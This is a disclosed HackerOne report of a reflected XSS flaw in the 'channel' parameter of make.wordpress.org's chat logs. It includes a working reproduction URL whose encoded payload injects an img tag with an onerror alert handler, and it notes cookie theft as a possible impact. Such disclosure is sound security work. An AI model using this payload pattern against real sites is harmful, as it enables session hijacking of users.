---
title: "Reflected XSS on https://make.wordpress.org via 'channel' parameter"
type: raw-vuln-report
source: hackerone
program: wordpress
platform_id: "659419"
url: https://hackerone.com/reports/659419
severity: high
state: closed
published: 2019-08-26
submitted: 2019-07-25
fetched_at: 2026-11-04
immutable: true
---

# Reflected XSS on https://make.wordpress.org via 'channel' parameter

## Report Details
- **Report ID**: 659419
- **URL**: https://hackerone.com/reports/659419
- **State**: Closed
- **Severity**: high
- **Submitted**: 2019-07-25T10:56:27.823Z
- **Disclosed**: 2019-08-26T00:45:03.993Z

## Reporter
- **Username**: gnux
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: wordpress

## Vulnerability Information
Hi there,
I just found a reflected XSS on make.wordpress.org domain.

steps to reproduce : 
1. visit this link :
https://make.wordpress.org/chat/logs?channel=16%22%3E%3Cimg%20src=x%20onerror=alert(document.domain)%3E&date=2019-07-21&no_bots=1
2. xss pop up will occurs

POC:
see:wp reflected xss.png

Note: it works on the latest version of firefox

## Impact

some of xss impact like stealing cookies, session hijacking, etc ..

## Attachments
- wp_reflected_xss.png
